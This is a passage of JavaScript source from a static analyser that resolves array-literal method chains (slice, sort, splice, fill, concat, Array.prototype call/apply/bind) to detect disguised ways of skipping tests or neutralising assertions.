        iteratorTailAfter(closeParen + 1, matches),
        transform, method === 'entries');
    }
    const next = extractionAfter(closeParen + 1, matches);
    if (!next) return null;
    if (method === 'slice') {
      if (argParts.length > 2) return null;
      const start = argParts.length < 1
        ? null : literalInteger(argParts[0], null);
      const end = argParts.length < 2
        ? null : literalIntegerDefault(argParts[1], null);
      if (start === undefined || end === undefined) {
        return null;
      }
      return { end: next.end, kind: 'method',
        pick: (parts) => next.pick(parts.slice(
          start === null ? undefined : start,
          end === null ? undefined : end)) };
    }
    if (method === 'flat') {
      if (argParts.length > 1) return null;
      const depth = argParts.length === 0
        ? 1 : literalIntegerDefault(argParts[0], 1);
      if (depth === undefined) return null;
      const capped = Math.max(0, Math.min(depth, 16));
      return { end: next.end, kind: 'method',
        pick: (parts) => {
          let flat = parts;
          for (let d = 0; d < capped; d++) {
            flat = flattenParts(flat);
          }
          return next.pick(flat);
        } };
    }
    if (method === 'toReversed' || method === 'reverse') {
      if (!argParts.every(isInertArg)) return null;
      return { end: next.end, kind: 'method',
        pick: (parts) => next.pick([...parts].reverse()) };
    }
    if (method === 'splice' || method === 'toSpliced') {
      const inserted = argParts.slice(2);
      if (!inserted.every(isInertItem)) return null;
      const start = argParts.length === 0
        ? null : literalInteger(argParts[0], null);
      const deleteCount = argParts.length < 2
        ? null : literalInteger(argParts[1], null);
      if (start === undefined || deleteCount === undefined) {
        return null;
      }
      return { end: next.end, kind: 'method',
        pick: (parts) => {
          if (argParts.length === 0) {
            // splice() removes nothing; toSpliced()
            // copies the whole array.
            return next.pick(method === 'splice'
              ? [] : parts);
          }
          const len = parts.length;
          const actualStart = start < 0
            ? Math.max(len + start, 0)
            : Math.min(start, len);
          const actualDelete = deleteCount === null
            ? len - actualStart
            : Math.max(0, Math.min(deleteCount,
                len - actualStart));
          return next.pick(method === 'splice'
            ? parts.slice(actualStart,
                actualStart + actualDelete)
            : [...parts.slice(0, actualStart), ...inserted,
                ...parts.slice(
                  actualStart + actualDelete)]);
        } };
    }
    if (method === 'sort' || method === 'toSorted') {
      // Round-25 متوسط 1: [test].sort()[0].skip and
      // the toSorted twin (assert/process/Reflect
      // kin) — the sort pair beside the reverse pair
      // round 24 closed. Default sort compares the
      // elements' string forms (holes/undefined
      // last), so where every element's string form
      // is known here (a literal, a pinned binding)
      // the sorted order is read exactly:
      // [test, 0].sort()[0] is the 0 and throws on
      // .skip, [assert, 'x'].sort()[1] is the 'x'.
      // Where the order is not determined (an unknown
      // element, a comparator, a tie), a dangerous
      // element that could land on the selected
      // index is the one unwrapped — an ambiguous
      // sort of a pinned binding is unreviewed
      // surface, and a selection no dangerous element
      // can reach keeps its precision.
      // A comparator spelled as an arrow/function
      // whose body is one literal is inert to blank;
      // any other callable argument is left alone so
      // a disabling call in it stays visible.
      const isInertComparator = (part) => {
        const trimmed = part.text.trim();
        const lead = part.text.length -
          part.text.trimStart().length;
        const bodyOf = (body, at) =>
          literalScalar({ text: body, at }) !== null;
        const arrow = /^(?:\([^)]*\)|[A-Za-z_$][\w$]*)\s*=>\s*/.exec(trimmed);
        if (arrow) {
          const body = trimmed.slice(arrow[0].length);
          const block = /^\{\s*return\s+([\s\S]*?);?\s*\}$/
            .exec(body);
          return bodyOf(block ? block[1] : body,
            part.at + lead + arrow[0].length);
        }
        const fn = /^function\s*(?:[A-Za-z_$][\w$]*)?\s*\([^)]*\)\s*\{\s*return\s+([\s\S]*?);?\s*\}$/
          .exec(trimmed);
        return fn !== null &&
          bodyOf(fn[1], part.at + lead);
      };
      if (!argParts.every((part) =>
          isInertArg(part) || isInertComparator(part))) {
        return null;
      }
      let comparator = false;
      if (argParts.length > 0) {
        const arg = literalScalar(argParts[0]);
        if (arg && arg.kind !== 'undefined') {
          return null; // sort(non-function) throws
        }
        comparator = !arg;
      }
      const SORT_KEYS = {
        'test': 'function', 'it': 'function',
        'describe': 'function', 'suite': 'function',
        'assert': 'function', 'require': 'function',
        'Object': 'function Object() { [native code] }',
        'process': '[object process]',
        'Reflect': '[object Reflect]',
        'globalThis': '[object global]',
        'global': '[object global]'
      };
      const sortKey = (part) => {
        if (isHole(part)) return { rank: 2, key: '' };
        const scalar = literalScalar(part);
        if (scalar) {
          return scalar.kind === 'undefined'
            ? { rank: 2, key: '' }
            : { rank: 0, key: String(scalar.value) };
        }
        const trimmed = part.text.trim();
        if (/^[A-Za-z_$][\w$]*$/.test(trimmed) &&
            SORT_KEYS[trimmed]) {
          return { rank: 0, key: SORT_KEYS[trimmed] };
        }
        return null;
      };
      const isDangerPart = (part) =>
        DANGER_ROOTS.has(rootOf(part.text)) ||
        /\b(?:test|it|describe|suite|assert|process|Object|Reflect|require|globalThis|global)\b/
          .test(part.text);
      return { end: next.end, kind: 'method',
        pick: (parts) => {
          if (parts.length <= 1) return next.pick(parts);
          const keys = parts.map(sortKey);
          const determined = !comparator &&
            keys.every((k) => k !== null) &&
            parts.every((part, i) =>
              parts.every((other, j) =>
                i === j ||
                keys[i].rank !== keys[j].rank ||
                keys[i].key !== keys[j].key ||
                part.text.trim() === other.text.trim()));
          if (determined) {
            const sorted = parts
              .map((part, i) => ({ part, key: keys[i], i }))
              .sort((a, b) =>
                a.key.rank - b.key.rank ||
                (a.key.key < b.key.key ? -1
                  : a.key.key > b.key.key ? 1 : a.i - b.i))
              .map((entry) => entry.part);
            return next.pick(sorted);
          }
          const dangerAt = parts
            .map((part, i) => i)
            .filter((i) => isDangerPart(parts[i]));
          if (dangerAt.length === 0 || !sourceText) {
            // The decoded pass cannot read string
            // elements back, so an order the source
            // pass determined exactly ([assert, 'x']
            // .sort()[1] is the 'x') looks ambiguous
            // there; it must not overrule the source
            // pass's precision. Ambiguous-in-source
            // sorts are flagged by that pass.
            return next.pick(parts);
          }
          if (next.kind === 'index' ||
              next.kind === 'at' ||
              next.kind === 'pop' ||
              next.kind === 'shift') {
            const idx = next.kind === 'index' ? next.k
              : next.kind === 'at'
                ? (next.k < 0 ? parts.length + next.k
                    : next.k)
                : next.kind === 'pop'
                  ? parts.length - 1 : 0;
            if (idx < 0 || idx >= parts.length) {
              return null;
            }
            for (const i of dangerAt) {
              // Positions this element can reach: known
              // keys definitely before/after it bound
              // the range; unknown elements and a
              // comparator leave it open.
              let minPos = 0;
              let maxPos = parts.length - 1;
              if (!comparator && keys[i]) {
                parts.forEach((part, j) => {
                  if (j === i || !keys[j]) return;
                  if (keys[j].rank < keys[i].rank ||
                      (keys[j].rank === keys[i].rank &&
                       keys[j].key < keys[i].key)) {
                    minPos++;
                  } else if (keys[j].rank > keys[i].rank ||
                      (keys[j].rank === keys[i].rank &&
                       keys[j].key > keys[i].key)) {
                    maxPos--;
                  }
                });
              }
              if (idx >= minPos && idx <= maxPos) {
                return selectSpan(parts, 'index', i);
              }
            }
            const fallback = parts.findIndex(
              (part) => !isHole(part) &&
                !isDangerPart(part));
            return fallback === -1 ? null
              : selectSpan(parts, 'index', fallback);
          }
          return next.pick(
            parts.map(() => parts[dangerAt[0]]));
        } };
    }
    if (method === 'copyWithin') {
      // Round-25 متوسط 1: [0, test].copyWithin(0, 1)
      // [0].skip — copyWithin(target, start, end)
      // copies a slice of the literal onto itself;
      // the copied elements are read with the real
      // relative-index semantics, holes included.
      if (argParts.length > 3 &&
          !argParts.slice(3).every(isInertArg)) {
        return null;
      }
      const target = literalIntegerDefault(
        argParts[0], 0);
      const start = literalIntegerDefault(
        argParts[1], 0);
      const end = literalIntegerDefault(
        argParts[2], null);
      if (target === undefined || start === undefined ||
          end === undefined) {
        return null;
      }
      return { end: next.end, kind: 'method',
        pick: (parts) => {
          const len = parts.length;
          const rel = (value, fallback) => {
            const v = value === null ? fallback : value;
            return v < 0 ? Math.max(len + v, 0)
              : Math.min(v, len);
          };
          const to = rel(target, 0);
          const from = rel(start, 0);
          const final = rel(end, len);
          const count = Math.min(final - from, len - to);
          const result = [...parts];
          for (let i = 0; i < count; i++) {
            result[to + i] = parts[from + i];
          }
          return next.pick(result);
        } };
    }
    if (method === 'with' || method === 'fill') {
      // The remaining array-returning kin:
      // [foo].with(0, test)[0].skip replaces one
      // element, [foo].fill(test)[0].skip fills a
      // range with one value; both read exactly.
      if (method === 'with') {
        if (argParts.length !== 2 ||
            !isInertItem(argParts[1])) {
          return null;
        }
        const index = literalIntegerDefault(
          argParts[0], 0);
        if (index === undefined) return null;
        const value = argParts[1];
        return { end: next.end, kind: 'method',
          pick: (parts) => {
            const idx = index < 0
              ? parts.length + index : index;
            if (idx < 0 || idx >= parts.length) {
              return null; // with() throws RangeError
            }
            const result = [...parts];
            result[idx] = value;
            return next.pick(result);
          } };
      }
      if (argParts.length > 3 &&
          !argParts.slice(3).every(isInertArg)) {
        return null;
      }
      if (argParts.length > 0 &&
          !isInertItem(argParts[0])) {
        return null;
      }
      const start = literalIntegerDefault(
        argParts[1], 0);
      const end = literalIntegerDefault(
        argParts[2], null);
      if (start === undefined || end === undefined) {
        return null;
      }
      // fill() fills undefined: a synthetic 0 stands
      // for it (both throw on a member read).
      const value = argParts[0] ||
        { text: '0', at: pos, replacementChar: '0' };
      return { end: next.end, kind: 'method',
        pick: (parts) => {
          const len = parts.length;
          const rel = (v, fallback) => {
            const n = v === null ? fallback : v;
            return n < 0 ? Math.max(len + n, 0)
              : Math.min(n, len);
          };
          const from = rel(start, 0);
          const final = rel(end, len);
          const result = parts.map((part, i) =>
            i >= from && i < final ? value : part);
          return next.pick(result);
        } };
    }
    if (method === 'concat') {
      // A literal/plain tail is read exactly; a named
      // tail keeps the literal's own elements in place
      // and only a selection landing inside them is
      // read. An argument carrying a call is never
      // blanked: the extraction is left alone and the
      // scans read the call where it sits.
      const tail = [];
      let tailKnown = true;
      for (const arg of argParts) {
        const trimmed = arg.text.trim();
        if (trimmed[0] === '[' && isWholeWrapped(trimmed)) {
          const openAt = arg.at + arg.text.indexOf('[');
          const elements = elementList(
            text.slice(openAt + 1,
              arg.at + arg.text.trimEnd().length - 1),
            openAt + 1);
          if (!elements.every((el) =>
              isHole(el) || isInertItem(el))) {
            return null;
          }
          tail.push(...elements);
        } else if (isInertItem(arg)) {
          tail.push(arg);
          if (isPlainRef(arg)) tailKnown = false;
        } else {
          return null;
        }
      }
      return { end: next.end, kind: 'method',
        pick: (parts) => tailKnown
          ? next.pick([...parts, ...tail])
          : (next.kind === 'shift' ||
              ((next.kind === 'index' ||
                next.kind === 'at') &&
               next.k >= 0 && next.k < parts.length))
            ? next.pick(parts) : null };
    }
    return null;
  };
  // Every element other than the selected one is
  // evaluated and then blanked by the unwrap, so it
  // must be inert; a nested array/spread element
  // holding the selection is checked recursively.
  const elementsInert = (parts, span, depth) =>
    (depth || 0) <= 8 && parts.every((part) => {
      if (isHole(part)) return true;
      const contains = span.start >= part.at &&
        span.start < part.at + part.text.length;
      if (!contains) return isInertExpr(part);
      const trimmed = part.text.trim();
      const arrayAt = trimmed.startsWith('[')
        ? part.at + part.text.indexOf('[')
        : /^\.\.\.\s*\[/.test(trimmed)
          ? part.at + part.text.indexOf('[',
              part.text.indexOf('...'))
          : -1;
      if (arrayAt !== -1 && trimmed.endsWith(']')) {
        return elementsInert(elementList(
          text.slice(arrayAt + 1,
            part.at + part.text.trimEnd().length - 1),
          arrayAt + 1), span, (depth || 0) + 1);
      }
      if (trimmed.startsWith('...')) {
        // Round-27 متوسط: the selection sits inside
        // a spread literal iterator; its other
        // elements and extras are blanked with it.
        const lead = part.text.length -
          part.text.trimStart().length;
        const iterable = literalIterableParts({
          text: part.text.slice(lead + 3),
          at: part.at + lead + 3
        }, 0);
        return Boolean(iterable) &&
          iterable.extras.every((extra) =>
            isInertExpr(extra)) &&
          elementsInert(iterable.parts, span,
            (depth || 0) + 1);
      }
      if (part.pairParts) {
        // An entries() pair holding the selection:
        // the other half is blanked with it.
        return elementsInert(part.pairParts, span,
          (depth || 0) + 1);
      }
      return true;
    });
  // Round-27 متوسط: a selection landing on an
  // entries() pair ([...[test].entries()][0][1],
  // new Map([[0,test]]).entries().next().value[1])
  // chains into the pair selection after it, read
  // with the same extraction semantics — selecting
  // the index half unwraps to the synthetic 0 it
  // is and stays green, selecting the value half
  // unwraps to the value.
  const chainPairSpan = (span, end, matches) => {
    if (!span || !span.part || !span.part.pairParts) {
      return { span, end };
    }
    const next = extractionAfter(end, matches);
    // The pair alone is an array, not its value:
    // [...[assert].entries()][0].ok = … assigns on
    // the pair and neutralizes nothing, so an
    // unchained pair selection refuses the unwrap
    // instead of keeping the value half bare.
    if (!next) return { span: null, end };
    const chained = next.pick(span.part.pairParts);
    return chained ? { span: chained, end: next.end }
      : { span: null, end };
  };
  const arrayEdit = (at, matches) => {
    const close = matches.get(at);
    if (close === undefined || close - at > 1000) return null;
    const ext = extractionAfter(close + 1, matches);
    if (!ext) return null;
    const inside = text.slice(at + 1, close);
    const rawParts = elementList(inside, at + 1);
    // Round-27 متوسط: spread elements expand to
    // the elements they yield ([...new Set([test])],
    // [...[test].values()], [...[test].entries()])
    // before the selection is read; a spread this
    // cannot expand (...foo) falls back to the raw
    // parts, as before.
    const parts = expandParts(rawParts, 0) || rawParts;
    // Round-33 متوسط: an empty literal is no
    // refusal by itself — [].concat([test])[0]
    // and [].splice(0, 0, test)[0] select the
    // element the extraction inserts, while a
    // selection landing on nothing ([].slice()[0])
    // picks null below and stays green.
    const trailingComma = sourceText
      ? sourceText.slice(at + 1, close).trimEnd()
          .endsWith(',')
      : /,\s?$/.test(inside);
    const multi = parts.length > 1 || trailingComma;
    const prev = prevInfo(at);
    if (prev.word && !PREV_ALLOW.has(prev.word) && !multi) {
      // o[test][0] / rows[i].pop(): a member bracket,
      // not an array literal. A multi-element or
      // trailing-comma bracket cannot be a member
      // bracket at all, so it is the literal.
      return null;
    }
    if ((prev.char === ')' || prev.char === ']' ||
         prev.char === '}') && !multi &&
        ext.kind === 'index') {
      // foo()[test][0]: member bracket again. The
      // method/multi forms after a block or condition
      // are statements and unwrap, and so is the
      // index form after a control-flow condition
      // (if (x) [test][0].skip is a statement, not a
      // member bracket on a call result).
      let afterCondition = false;
      if (prev.char === ')') {
        let i = at - 1;
        while (i >= 0 && /\s/.test(text[i])) i--;
        const open = matches.get(i);
        const before = open === undefined
          ? { word: '' } : prevInfo(open);
        afterCondition = ['if', 'for', 'while', 'switch',
          'catch', 'with'].includes(before.word);
      }
      if (!afterCondition) return null;
    }
    if (prev.char === '.' && !multi) return null;
    const picked = ext.pick(parts);
    const { span, end } = chainPairSpan(picked,
      ext.end, matches);
    if (!span || !elementsInert(parts, span, 0)) {
      return null;
    }
    const edit = { start: at, end,
      keepStart: span.start, keepEnd: span.end };
    if (span.replacements) {
      edit.replacements = span.replacements;
    } else if (span.wrap) {
      // Re-parenthesize the selected value in place
      // (offsets preserved): [0 && test][0].skip
      // unwraps to (0 && test).skip, which the next
      // pass reads as the 0 it selects, never as
      // test.skip.
      edit.replacements = [
        { at, char: '(' }, { at: end - 1, char: ')' }
      ];
    }
    return edit;
  };
  // Round-33 متوسط: an extraction method read off
  // Array.prototype (or a literal array's own
  // method) and invoked on a literal array —
  // Array.prototype.at.call([test], 0),
  // Array.prototype.slice.call([test])[0], the
  // apply/bind/bracket/globalThis spellings and
  // the pop/shift/concat/flat/reverse/splice/
  // sort/copyWithin/with/fill/entries/values/keys
  // kin alike. The direct [test].at(0) spelling
  // was already judged by extractionAfter; this
  // channel rewrites the prototype invocation to
  // exactly that spelling (receiver and argument
  // text copied whole, so nothing evaluated is
  // blanked) and the next pass judges it with the
  // same precision: a foo selection, a literal
  // selection and a missing selection stay green,
  // a callback method (map/filter/find — the
  // documented callback-extraction bound, spelled
  // Array.prototype.map.call([test], x => x)
  // included) is no extraction method here and
  // refuses, and a receiver aliased through a
  // variable stays the documented dataflow bound.
  // A literal array-like receiver
  // ({0: test, length: 1}) is spelled as the
  // array it reads as, and an Array.of/from
  // receiver as the array it builds; a getter/
  // unknown entry refuses. A shadowed Array name
  // refuses; globalThis.Array reads exactly.
  const arrayPrototypeEdit = (at, matches) => {
    const METHODS = new Set([
      'at', 'pop', 'shift', 'slice', 'flat',
      'concat', 'toReversed', 'reverse', 'splice',
      'toSpliced', 'toSorted', 'sort', 'copyWithin',
      'with', 'fill', 'entries', 'values', 'keys'
    ]);
    const prev = prevInfo(at);
    if (prev.char === '.' || prev.word === 'new' ||
        prev.word === 'delete' ||
        (prev.word && !PREV_ALLOW.has(prev.word))) {
      return null;
    }
    let method = null;
    let cursor = -1;
    if (text[at] === '[') {
      const close = matches.get(at);
      if (close === undefined || close - at > 1000) {
        return null;
      }
      // The method's own array is blanked by the
      // rewrite, so every element it evaluates
      // must be inert ([test.skip('a')].at.call
      // keeps its disabling call where it sits).
      const sourceParts = elementList(
        text.slice(at + 1, close), at + 1);
      if (!sourceParts.every((part) =>
          isHole(part) || isInertExpr(part))) {
        return null;
      }
      let member = memberNameAfter(close + 1,
        matches);
      if (member && member.name === '__proto__') {
        member = memberNameAfter(member.end, matches);
      }
      if (!member || !METHODS.has(member.name)) {
        return null;
      }
      method = member.name;
      cursor = member.end;
    } else if (/^(?:(?:globalThis|global)\s*(?:\?\.\s*|\.\s*))?Object(?![\w$])/
        .test(text.slice(at, at + 64))) {
      // Object.getPrototypeOf([]).at.call([test], 0):
      // the prototype of a literal array, read
      // exactly; a shadowed Object refuses.
      if (at > 0 && /[\w$]/.test(text[at - 1])) {
        return null;
      }
      const head =
        /^(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?Object(?![\w$])/
          .exec(text.slice(at, at + 64));
      if (!head[1] && isDeclaredName('Object')) {
        return null;
      }
      const getter = memberNameAfter(
        at + head[0].length, matches);
      if (!getter ||
          getter.name !== 'getPrototypeOf') {
        return null;
      }
      const call = callArgsAfter(getter.end, matches);
      if (!call || call.args.length !== 1) {
        return null;
      }
      const arg = call.args[0];
      const argTrimmed = arg.text.trim();
      const argLead = arg.text.length -
        arg.text.trimStart().length;
      let sourceOk = false;
      if (argTrimmed[0] === '[' &&
          isWholeWrapped(argTrimmed)) {
        const sourceParts = elementList(
          text.slice(arg.at + argLead + 1,
            arg.at + argLead + argTrimmed.length - 1),
          arg.at + argLead + 1);
        sourceOk = sourceParts.every((part) =>
          isHole(part) || isInertExpr(part));
      }
      if (!sourceOk) return null;
      const member = memberNameAfter(call.end,
        matches);
      if (!member || !METHODS.has(member.name)) {
        return null;
      }
      method = member.name;
      cursor = member.end;
    } else {
      if (at > 0 && /[\w$]/.test(text[at - 1])) {
        return null;
      }
      const head =
        /^(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?Array(?![\w$])/
          .exec(text.slice(at, at + 64));
      if (!head) return null;
      if (!head[1] && isDeclaredName('Array')) {
        return null;
      }
      const proto = memberNameAfter(
        at + head[0].length, matches);
      if (!proto || proto.name !== 'prototype') {
        return null;
      }
      const member = memberNameAfter(proto.end,
        matches);
      if (!member || !METHODS.has(member.name)) {
        return null;
      }
      method = member.name;
      cursor = member.end;
    }
    const applyArgs = (listArg, extra) => {
      if (!extra.every((arg) => isInertExpr(arg))) {
        return null;
      }
      if (!listArg) return [];
      const scalar = literalScalar(listArg);
      if (scalar && (scalar.kind === 'null' ||
          scalar.kind === 'undefined')) {
        return [];
      }
      const container = literalContainer(listArg);
      if (!container) return null;
      if (container.kind === 'array') {
        return expandParts(container.parts, 0);
      }
      const entries = container.entries;
      if (entries.some((entry) => entry.unknown ||
          entry.key === undefined ||
          entry.keyInert === false || entry.getter)) {
        return null;
      }
      const byKey = new Map(entries.map((entry) =>
        [entry.key, entry]));
      const lengthEntry = byKey.get('length');
      const length = lengthEntry && lengthEntry.value
        ? literalInteger(lengthEntry.value, undefined)
        : undefined;
      if (length === undefined || length < 0 ||
          length > 64 ||
          entries.some((entry) =>
            entry.key !== 'length' &&
            !/^(0|[1-9]\d*)$/.test(entry.key) &&
            !entry.inert)) {
        return null;
      }
      const parts = [];
      for (let k = 0; k < length; k++) {
        const entry = byKey.get(String(k));
        parts.push(entry && entry.value
          ? entry.value
          : { text: '0', at: listArg.at,
              replacementChar: '0' });
      }
      return parts;
    };
    // The same extraction method spelled as an
    // argument (Array.prototype.at, [].at, the
    // bracket/globalThis kin), for the
    // Function.prototype layer below.
    const sameMethodArg = (part) => {
      if (!part) return false;
      const lead = part.text.length -
        part.text.trimStart().length;
      const start = part.at + lead;
      const partEnd = part.at +
        part.text.trimEnd().length;
      if (text[start] === '[') {
        const close = matches.get(start);
        if (close === undefined) return false;
        const sourceParts = elementList(
          text.slice(start + 1, close), start + 1);
        if (!sourceParts.every((entry) =>
            isHole(entry) || isInertExpr(entry))) {
          return false;
        }
        const member = memberNameAfter(close + 1,
          matches);
        return Boolean(member &&
          member.name === method &&
          member.end === partEnd);
      }
      const head =
        /^(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?Array(?![\w$])/
          .exec(text.slice(start, start + 64));
      if (!head ||
          (!head[1] && isDeclaredName('Array'))) {
        return false;
      }
      const proto = memberNameAfter(
        start + head[0].length, matches);
      if (!proto || proto.name !== 'prototype') {
        return false;
      }
      const member = memberNameAfter(proto.end,
        matches);
      return Boolean(member &&
        member.name === method &&
        member.end === partEnd);
    };
    let receiver = null;
    let boundArgs = [];
    let args = null;
    let end = -1;
    for (let layer = 0; layer < 5; layer++) {
      // The Function.prototype layer:
      // Array.prototype.at.call.call(
      // Array.prototype.at, [test], 0) and its
      // apply/bind kin invoke the same method
      // with the receiver and arguments that
      // follow it in the outer call/apply list.
      if (receiver === null) {
        const inner = memberNameAfter(cursor,
          matches);
        const outer = inner &&
          ['call', 'apply', 'bind']
            .includes(inner.name)
          ? memberNameAfter(inner.end, matches)
          : null;
        if (outer &&
            ['call', 'apply'].includes(outer.name)) {
          const call = callArgsAfter(outer.end,
            matches);
          if (call && sameMethodArg(call.args[0])) {
            const innerArgs = outer.name === 'call'
              ? call.args.slice(1)
              : applyArgs(call.args[1],
                  call.args.slice(2));
            if (!innerArgs ||
                innerArgs.length === 0) {
              return null;
            }
            receiver = innerArgs[0];
            if (inner.name === 'bind') {
              boundArgs = innerArgs.slice(1);
              cursor = call.end;
              continue;
            }
            args = inner.name === 'call'
              ? innerArgs.slice(1)
              : applyArgs(innerArgs[1],
                  innerArgs.slice(2));
            if (!args) return null;
            end = call.end;
            break;
          }
        }
      }
      const member = memberNameAfter(cursor, matches);
      if (member &&
          ['call', 'apply', 'bind']
            .includes(member.name)) {
        const call = callArgsAfter(member.end,
          matches);
        if (!call) return null;
        if (member.name === 'bind') {
          if (call.args.length === 0) return null;
          if (receiver === null) {
            receiver = call.args[0];
          } else if (!isInertExpr(call.args[0])) {
            return null;
          }
          boundArgs = [...boundArgs,
            ...call.args.slice(1)];
          cursor = call.end;
          continue;
        }
        if (receiver === null) {
          if (call.args.length === 0) return null;
          receiver = call.args[0];
          args = member.name === 'call'
            ? call.args.slice(1)
            : applyArgs(call.args[1],
                call.args.slice(2));
        } else {
          if (call.args.length > 0 &&
              !isInertExpr(call.args[0])) {
            return null;
          }
          const rest = member.name === 'call'
            ? call.args.slice(1)
            : applyArgs(call.args[1],
                call.args.slice(2));
          args = rest && [...boundArgs, ...rest];
        }
        if (!args) return null;
        end = call.end;
        break;
      }
      if (receiver !== null) {
        const template = templateCallAfter(cursor);
        if (template) {
          // A bound extraction method called as a
          // tag: its argument is the strings array,
          // which every extraction method here
          // reads as the 0 it converts to (concat
          // appends it past the receiver's own
          // elements, where a selection throws on
          // .skip exactly as the synthetic 0 does).
          args = [...boundArgs,
            { text: '0', at: template.start }];
          end = template.end;
          break;
        }
        const call = callArgsAfter(cursor, matches);
        if (call) {
          args = [...boundArgs, ...call.args];
          end = call.end;
          break;
        }
      }
      return null;
    }
    if (!receiver || !args || end === -1) return null;
    // The receiver as the array literal it reads
    // as, or null when it is no literal array /
    // array-like (a variable carrier is dataflow).
    const receiverTextOf = (receiverPart, depth) => {
      if ((depth || 0) > 4) return null;
      let part = receiverPart;
      for (;;) {
        const trimmed = part.text.trim();
        if (trimmed[0] === '(' &&
            isWholeWrapped(trimmed)) {
          const lead = part.text.length -
            part.text.trimStart().length;
          part = {
            text: part.text.slice(lead + 1,
              lead + trimmed.length - 1),
            at: part.at + lead + 1 };
          continue;
        }
        break;
      }
      const container = literalContainer(part);
      if (!container) {
        // Array.of(test) / Array.from([test]) as
        // the receiver is the literal array it
        // builds; a mapping callback is callback
        // extraction and refuses, as in arrayOfEdit.
        const trimmed = part.text.trim();
        const lead = part.text.length -
          part.text.trimStart().length;
        const head =
          /^(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?Array(?![\w$])/
            .exec(trimmed);
        if (!head ||
            (!head[1] && isDeclaredName('Array'))) {
          return null;
        }
        const member = memberNameAfter(
          part.at + lead + head[0].length, matches);
        if (!member ||
            !['of', 'from'].includes(member.name)) {
          return null;
        }
        const call = callArgsAfter(member.end,
          matches);
        if (!call ||
            call.end !== part.at +
              part.text.trimEnd().length) {
          return null;
        }
        if (member.name === 'from') {
          return call.args.length === 1
            ? receiverTextOf(call.args[0],
                (depth || 0) + 1)
            : null;
        }
        const elements = [];
        for (const arg of call.args) {
          const argTrimmed = arg.text.trim();
          if (/^\.\.\./.test(argTrimmed)) {
            const argLead = arg.text.length -
              arg.text.trimStart().length;
            const inner = literalContainer({
              text: arg.text.slice(argLead + 3),
              at: arg.at + argLead + 3 });
            const parts = inner &&
              inner.kind === 'array' &&
              expandParts(inner.parts, 0);
            if (!parts) return null;
            elements.push(...parts.map((entry) =>
              entry.text.trim()));
          } else {
            elements.push(argTrimmed);
          }
        }
        return '[' + elements.join(',') + ']';
      }
      if (container.kind === 'array') {
        return part.text.trim();
      }
      const entries = container.entries;
      if (entries.some((entry) => entry.unknown ||
          entry.key === undefined ||
          entry.keyInert === false || entry.getter)) {
        return null;
      }
      const byKey = new Map(entries.map((entry) =>
        [entry.key, entry]));
      const lengthEntry = byKey.get('length');
      const length = lengthEntry && lengthEntry.value
        ? literalInteger(lengthEntry.value, undefined)
        : undefined;
      if (length === undefined || length < 0 ||
          length > 64 ||
          entries.some((entry) =>
            entry.key !== 'length' &&
            (!/^(0|[1-9]\d*)$/.test(entry.key) ||
             Number(entry.key) >= length) &&
            !entry.inert)) {
        return null;
      }
      const elements = [];
      for (let k = 0; k < length; k++) {
        const entry = byKey.get(String(k));
        elements.push(entry && entry.value
          ? entry.value.text.trim() : '');
      }
      return '[' + elements.join(',') + ']';
    };
    const receiverText = receiverTextOf(receiver, 0);
    if (receiverText === null) return null;
    const argTexts = [];
    for (const arg of args) {
      const trimmed = arg.text.trim();
      if (/^\.\.\./.test(trimmed)) {
        const lead = arg.text.length -
          arg.text.trimStart().length;
        const container = literalContainer({
          text: arg.text.slice(lead + 3),
          at: arg.at + lead + 3 });
        const parts = container &&
          container.kind === 'array' &&
          expandParts(container.parts, 0);
        if (parts) {
          argTexts.push(...parts.map((part) =>
            part.text.trim()));
          continue;
        }
      }
      argTexts.push(trimmed);
    }
    const spelled = receiverText + '.' + method +
      '(' + argTexts.join(',') + ')';
    if (spelled.length > end - at) return null;
    return { start: at, end, keepStart: end,
      keepEnd: end,
      replacements: [...spelled].map((char, i) => ({
        at: at + i, char })) };
  };
  const splitOps = (inside, base) => {
    const parts = [];
    const ops = [];
    let depth = 0;
    let start = 0;
    for (let i = 0; i < inside.length; i++) {
      const c = inside[i];
      if (c === '(' || c === '[' || c === '{') depth++;
      else if (c === ')' || c === ']' || c === '}') depth--;
      else if (depth === 0 &&
          (inside.startsWith('||', i) ||
           inside.startsWith('&&', i) ||
           inside.startsWith('??', i))) {
        parts.push({ text: inside.slice(start, i),
          at: base + start });
        ops.push(inside.slice(i, i + 2));
        i++;
        start = i + 1;
      }
    }
    if (parts.length === 0) return null;
    parts.push({ text: inside.slice(start),
      at: base + start });
    return { parts, ops };
  };
  const sameBranch = (parts) => {
    if (!parts.every((p) => isAtom(p.text))) return false;
    const roots = parts.map((p) => rootOf(p.text));
    const normalized = parts.map((p) =>
      p.text.trim().replace(/\s+/g, ''));
    return normalized.every((n) => n === normalized[0]) ||
      roots.every((r) => r !== '' && r === roots[0]) ||
      roots.every((r) => DANGER_ROOTS.has(r));
  };
  // The known truthiness/nullishness of an operand or
  // condition, or null when it is not known here: a
  // literal scalar, a dangerous root (test/assert/
  // process/Object/Reflect/require/globalThis are
  // truthy objects/functions), an array/object/regex
  // literal, a negation/typeof/void of a known value,
  // a parenthesized/comma/assignment/logical value
  // whose selected part is known. An unknown atom
  // (foo || test) stays unknown — which branch runs
  // is dataflow, inside the documented bound.
  const truthiness = (part, depth) => {
    if ((depth || 0) > 8) return null;
    const trimmed = part.text.trim();
    const scalar = literalScalar(part);
    if (scalar) {
      if (scalar.kind === 'null' ||
          scalar.kind === 'undefined') {
        return { truthy: false, nullish: true };
      }
      if (scalar.kind === 'string') {
        return { truthy: scalar.value.length > 0,
          nullish: false };
      }
      if (scalar.kind === 'bigint') {
        return { truthy: BigInt(scalar.value) !== 0n,
          nullish: false };
      }
      return { truthy: Boolean(scalar.value),
        nullish: false };
    }
    if (isAtom(trimmed) && DANGER_ROOTS.has(rootOf(trimmed)) &&
        !trimmed.includes('(')) {
      return { truthy: true, nullish: false };
    }
    if ((trimmed[0] === '[' || trimmed[0] === '{') &&
        isWholeWrapped(trimmed) && isInertExpr(part)) {
      return { truthy: true, nullish: false };
    }
    if (trimmed === '') {
      // A blanked regex literal is a truthy object; a
      // blanked string was read as a scalar above.
      const src = partSource(part);
      if (src !== null && /^\/[^/*]/.test(src.trim())) {
        return { truthy: true, nullish: false };
      }
      return null;
    }
    const lead = part.text.length -
      part.text.trimStart().length;
    const subPart = (offset, length) => ({
      text: part.text.slice(lead + offset,
        length === undefined
          ? undefined : lead + offset + length),
